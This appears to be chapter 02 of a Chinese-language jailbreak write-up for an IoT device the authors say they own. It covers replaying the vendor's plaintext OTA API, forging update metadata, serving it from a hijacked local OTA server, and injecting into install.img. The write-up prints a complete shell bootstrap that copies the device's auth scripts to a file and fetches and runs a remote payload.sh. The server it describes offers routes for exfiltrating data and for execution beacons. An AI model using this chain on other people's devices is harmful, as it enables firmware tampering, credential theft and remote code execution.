# 02 · OTA 协议与 `install.img` 注入

> 本章是整条链路的核心：**先复刻 OTA，再伪造元数据，最后改安装器脚本**。
> 所有结论都来自自有设备与自有抓包，不包含任何厂商密钥。

## 1. 协议复刻

设备检查更新时向厂商服务发一个**明文 HTTP** 请求：

```http
POST /product/<productId>/<productToken>/ota/checkVersion HTTP/1.1
Host: iotapi.abupdate.com
Content-Type: application/json

{
  "timestamp": 1794572726,
  "sign": "<32 hex>",
  "mid": "<设备序列号>",
  "productId": "<productId>",
  "version": "4.8.6",
  "networkType": "WIFI"
}
```

实测语义：

| 改动 | 返回 | 结论 |
|---|---|---|
| 不改 | `4.8.6` 无更新 / 或返回可用包 | 正常 |
| 改 `version` 为低版本 | 返回对应差分包信息 | **`sign` 不绑 version** |
| 改 `mid` 为别的序列号 | `2103 Device not registered` | `sign` 绑设备 |
| 改 `sign` | `2001 The sign is error` | `sign` 是设备级签名 |
| `version <= 4.7.0` | `2101 No new updates were found` | 服务端有版本下限 |

版本与包体对应关系（实测）：

| 起始版本 | 包大小 | 目标 |
|---|---|---|
| 4.8.5 | 226 MB | 4.8.6 差分 |
| 4.8.0 | 908 MB | 4.8.6 差分 |
| ≤ 4.7.0 | — | 无更新 |

> 因为 `sign` 只绑设备，**同一台设备的 `sign` 可以复用**，只改 `version` 就能反复取不同版本的元数据。

## 2. 伪造元数据

服务端返回的 `data.version` 里包含下载所需的全部字段。我们只需要构造一份"看起来合法"的元数据：

| 字段 | 作用 | 改造点 |
|---|---|---|
| `versionName` | 版本号 | 改成比当前高（如 `99.99.91`），让设备认为有更新 |
| `fileSize` | 整包大小 | 必须与实际文件一致 |
| `md5` / `sha256` | 整包校验 | 按改后的镜像重算 |
| `segmentMd5` | **分段 MD5 数组** | 设备按这些边界发 Range 请求，边界可自定义 |
| `downloadUrl` | 下载地址 | 指向本地 OTA 服务 |
| `installType` / `packageType` | 安装方式 | 保持与原包一致 |

`segmentMd5` 的坑：厂商元数据里它是**被序列化成字符串的 JSON 数组**，不是原生数组。解析时要兼容两种形态（`src/ota/verify_segments.py` 已处理）。

## 3. 本地 OTA 服务

`src/ota/run_ota2.py` 同时提供两类端口：

| 端口 | 路由 | 用途 |
|---|---|---|
| 80 | `POST /product/<id>/<token>/ota/checkVersion` | 返回伪造元数据 |
| 80 | `GET /payload.sh` | 下发真正的侦察/利用脚本 |
| 80 | `GET /up?tag=&d=` | base64url 数据回传（落盘） |
| 80 | `GET /ping?tag=` | 脚本执行信标 |
| 14514 | `GET/HEAD /<image>.img` + Range | 固件下载 |

设备侧只需把 `iotapi.abupdate.com` 指到本机（hosts 劫持），并让设备连上本机热点。

```bash
# PC（管理员）
python src/ota/run_ota2.py --ip 192.168.137.1

# 设备：设置 → 检查更新 → 下载 → 安装
```

## 4. 改 `install.img`

### 4.1 原地改 ext4

`src/ota/build_diagnostic_ota.py` / `build_diag2.py` 做的事：

1. 从 RKFW 里定位 `install.img`；
2. 解析 ext4（`inspect_ext4.py`），找到目标 inode；
3. 把块 0 的内容替换成 bootstrap；
4. 更新 inode 的 `i_size`（单块内不需要扩块）；
5. 重算 `install.img` 在 RKAF 里的 CRC/MD5；
6. 重算整包 CRC32（poly `0x04C10DB7`）与末尾 MD5；
7. 按 50 MB 重新切段，生成新的 `segmentMd5`；
8. 输出镜像 + 元数据。

### 4.2 235 字节的 bootstrap

因为 `ydupdate_ab_ota.sh` 的 `i_size` 只有 235，bootstrap 必须塞进 235 字节。它只做一件事：把真正的 payload 拉下来执行。

```sh
#!/bin/sh
mkdir -p /userdisk/diag
{ echo S:$1:$2; cat /usr/bin/*auth*.sh; } >/userdisk/diag/S.txt 2>&1
i=0
while [ $i -lt 40 ]; do
  wget -qO /tmp/p.sh http://192.168.137.1/payload.sh && break
  i=$((i+1)); sleep 2
done
sh /tmp/p.sh S
exit 1
```

设计要点：

- **先写本地证据**（`/userdisk/diag/`），再尝试联网；没网也能留下痕迹；
- **重试 40 次 × 2 秒**，覆盖安装早期网络未就绪；
- **`exit 1` 是安全阀**：让安装判失败 → 不切换启动槽 → 重启回原系统；
- 不扩块、不改 ext4 元数据，失败面最小。

### 4.3 Round 1 结果

实际跑完整条链（检查更新 → 下载 951 MB → 安装 → 重启）后：

- 设备**没有变砖**，重启回到 4.8.6；
- 没有拿到 root，`/tmp/.adb_auth_verified` 未出现；
- 安装约 1 分钟完成，而我们的脚本会 `sleep` 很久 → 说明**脚本很可能没被执行**，或执行在恢复模式的临时 `/tmp` 里。

结论：注入点可能选错（安装器不走这个 wrapper），或安装器在恢复环境里执行、主系统看不到痕迹。

### 4.4 Round 2 设计

把 `install.img` 里三个可疑入口都换成不同标记的 bootstrap：

| 入口 | 标记 | 角色 |
|---|---|---|
| `ydupdate_ab_ota.sh` | `S` | wrapper 脚本（Round 1 已试） |
| `update_engine` | `E` | 安装器 ELF |
| `ota_download` | `D` | 下载器 ELF |

三者都写本地证据 + 回传服务器，看哪个标记先出现。镜像 `fw_4.8.6_diag2.img` 与 `ota_diag2.json` 已构建并通过分段校验（5 段、整包 MD5/SHA 一致），但**尚未在真机上跑 Round 2**。

## 5. 安全阀与失败模式

| 做法 | 结果 |
|---|---|
| 脚本 `exit 1` | 安装失败 → 不切槽 → 回原系统（已实测不变砖） |
| 脚本 `exit 0` | 安装可能被判成功 → 切到未写入的槽 → **可能开不了机** |
| 改 `system` 分区 | 差分无法直接刷，且会破坏校验 |
| 改 `boot`/`uboot` | 风险最高，必须保留 Maskrom |

## 6. 复现所需

- 与设备**完全匹配**的官方差分包（型号、版本、productId 一致）；
- Windows 热点 + hosts 劫持（`src/ota/enable_ota_hosts.ps1`）；
- Python 3（无第三方依赖）；
- 足够的磁盘（镜像 1 GB 级）。

> 仓库**不提供**固件。请自行从官方 OTA 获取，或从自己的设备备份。

---

下一篇：[03 · 访问、root 与开机钩子](03-access-root.md)
